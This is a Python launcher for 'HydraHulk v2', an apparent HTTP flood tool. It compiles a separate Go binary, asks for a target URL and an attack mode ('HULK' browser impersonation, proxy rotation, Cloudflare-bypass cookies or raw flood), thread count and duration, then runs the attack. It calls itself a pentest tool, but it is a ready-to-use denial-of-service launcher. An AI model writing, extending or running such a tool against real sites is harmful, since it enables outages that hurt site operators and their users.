#!/usr/bin/env python3
import os
import subprocess
import sys
import time
import shutil
from colorama import Fore, Style, init
init(autoreset=True)

def clear_screen():
    os.system('clear' if os.name == 'posix' else 'cls')

def print_logo():
    print(Fore.RED + Style.BRIGHT + """
    ██╗  ██╗███████╗███╗   ███╗███████╗     ██████╗ ███████╗███████╗
    ██║  ██║██╔════╝████╗ ████║██╔════╝    ██╔════╝ ██╔════╝██╔════╝
    ███████║█████╗  ██╔████╔██║█████╗      ██║  ███╗█████╗  █████╗  
    ██╔══██║██╔══╝  ██║╚██╔╝██║██╔══╝      ██║   ██║██╔══╝  ██╔══╝  
    ██║  ██║███████╗██║ ╚═╝ ██║███████╗    ╚██████╔╝███████╗███████╗
    ╚═╝  ╚═╝╚══════╝╚═╝     ╚═╝╚══════╝     ╚═════╝ ╚══════╝╚══════╝
                                                                    
    """)
    print(Fore.RED + Style.BRIGHT + "ToMmY's HydraHulk v2 - Auto-Compile Pentest Launcher\n")

def compile_hydrahulk():
    """Compile hydrahulk_v2.go → ./hydrahulk"""
    if os.path.isfile("./hydrahulk") and os.access("./hydrahulk", os.X_OK):
        print(Fore.GREEN + "[+] Binary ./hydrahulk ready ✓")
        return True
    
    print(Fore.YELLOW + "[+] Compiling hydrahulk_v2.go...")
    
    # Termux/Android optimized flags
    cmd = ["go", "build", "-ldflags", "-s -w -buildid=", "-trimpath", "-o", "hydrahulk", "hydrahulk_v2.go"]
    
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        if result.returncode == 0 and os.path.isfile("./hydrahulk"):
            os.chmod("./hydrahulk", 0o755)
            print(Fore.GREEN + f"[+] Compiled ✓ {os.path.getsize('./hydrahulk')} bytes")
            return True
        else:
            print(Fore.RED + f"[!] Compile failed:\n{result.stderr}")
            return False
    except Exception as e:
        print(Fore.RED + f"[!] Go compile error: {e}")
        print(Fore.YELLOW + "Install Go: pkg install golang")
        return False

def get_binary_path():
    if os.path.isfile("./hydrahulk") and os.access("./hydrahulk", os.X_OK):
        return "./hydrahulk"
    return None

def check_go_file():
    if not os.path.isfile("hydrahulk_v2.go"):
        print(Fore.RED + "[!] hydrahulk_v2.go not found in current directory!")
        print(Fore.YELLOW + "Make sure hydrahulk_v2.go is in the same folder")
        return False
    return True

def pentest_interactive():
    clear_screen()
    print_logo()
    
    # Check source file
    if not check_go_file():
        input(Fore.CYAN + "\nPress Enter to exit...")
        return
    
    print(Fore.GREEN + "[+] hydrahulk_v2.go found ✓")
    
    # Auto-compile
    if not compile_hydrahulk():
        input(Fore.CYAN + "\nPress Enter to exit...")
        return
    
    binary = get_binary_path()
    print(Fore.GREEN + f"[+] Ready: {binary}")
    
    # TARGET DISCOVERY
    print(Fore.CYAN + "\n" + "="*60)
    print(Fore.WHITE + Style.BRIGHT + "🎯 TARGET SETUP")
    print(Fore.CYAN + "="*60)
    
    target = input(Fore.CYAN + "🔘 Target URL: ").strip()
    if not target.startswith(('http://', 'https://')):
        target = "https://" + target.lstrip('https://http://')
    
    # MODE SELECTION
    print(Fore.CYAN + "\n" + "="*60)
    print(Fore.WHITE + Style.BRIGHT + "⚔️  ATTACK MODE")
    print(Fore.CYAN + "="*60)
    print("1. HULK (Browser impersonation)")
    print("2. PROXY (Proxy rotation)") 
    print("3. COOKIE (CF bypass cookies)")
    print("4. RAW (Pure flood)")
    
    mode_choice = input(Fore.CYAN + "🎯 Mode (1-4) [1]: ").strip() or "1"
    mode_map = {"1": "hulk", "2": "proxy", "3": "cookie", "4": "raw"}
    mode = mode_map.get(mode_choice, "hulk")
    
    # PROXY/COOKIE FILE
    file_path = ""
    if mode in ["proxy", "cookie"]:
        file_path = input(Fore.CYAN + f"📁 {mode.title()} file: ").strip()
        if file_path and not os.path.exists(file_path):
            print(Fore.RED + "[!] File not found - using HULK mode")
            mode = "hulk"
    
    # FIREPOWER
    print(Fore.CYAN + "\n" + "="*60)
    print(Fore.WHITE + Style.BRIGHT + "⚙️  CONFIG")
    print(Fore.CYAN + "="*60)
    
    threads = input(Fore.CYAN + "🔥 Threads [1000]: ").strip() or "1000"
    duration = input(Fore.CYAN + "⏱️  Seconds [120]: ").strip() or "120"
    post_data = input(Fore.CYAN + "📤 POST data: ").strip() if mode == "hulk" else ""
    
    # LAUNCH CONFIRM
    clear_screen()
    print_logo()
    print(Fore.GREEN + Style.BRIGHT + "🚀 MISSION BRIEF")
    print(Fore.WHITE + "="*60)
    print(f"🎯 Target:     {target}")
    print(f"⚔️  Mode:       {mode.upper()}")
    print(f"🔥 Threads:    {threads}")
    print(f"⏱️  Duration:   {duration}s")
    if file_path: print(f"📁 File:       {file_path}")
    if post_data: print(f"📤 POST:       {post_data[:40]}...")
    
    confirm = input(Fore.RED + "\n💥 DEPLOY HYDRAHULK? (y/N): ").strip().lower()
    if confirm != 'y': 
        print(Fore.YELLOW + "\n[+] Aborted")
        return
    
    # EXECUTE ATTACK
    cmd = [binary, "-site", target, "-mode", mode, "-threads", threads, "-duration", duration]
    if file_path: cmd += ["-file", file_path]
    if post_data: cmd += ["-data", post_data]
    
    print(Fore.RED + Style.BRIGHT + "\n💥" + "="*68 + "💥")
    print(Fore.RED + Style.BRIGHT + "           HYDRAHULK v2 ENGAGED - PENTEST LIVE")
    print(Fore.RED + "="*68 + "\n")
    
    proc = None
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, 
                              text=True, bufsize=1, universal_newlines=True)
        
        for line in iter(proc.stdout.readline, ''):
            print(line.rstrip())
        
        proc.wait()
        print(Fore.GREEN + Style.BRIGHT + "\n✅ PENTEST MISSION COMPLETE ✓")
        
    except KeyboardInterrupt:
        print(Fore.YELLOW + "\n⚠️  ABORTING...")
        if proc:
            proc.terminate()
            proc.wait(timeout=5)
    except Exception as e:
        print(Fore.RED + f"\n❌ ERROR: {e}")

def main():
    print(Fore.CYAN + "[+] ToMmY's HydraHulk Launcher v2")
    try:
        pentest_interactive()
    except KeyboardInterrupt:
        print(Fore.YELLOW + "\n[+] Exiting...")
    except Exception as e:
        print(Fore.RED + f"\n[!] {e}")

if __name__ == "__main__":
    main()
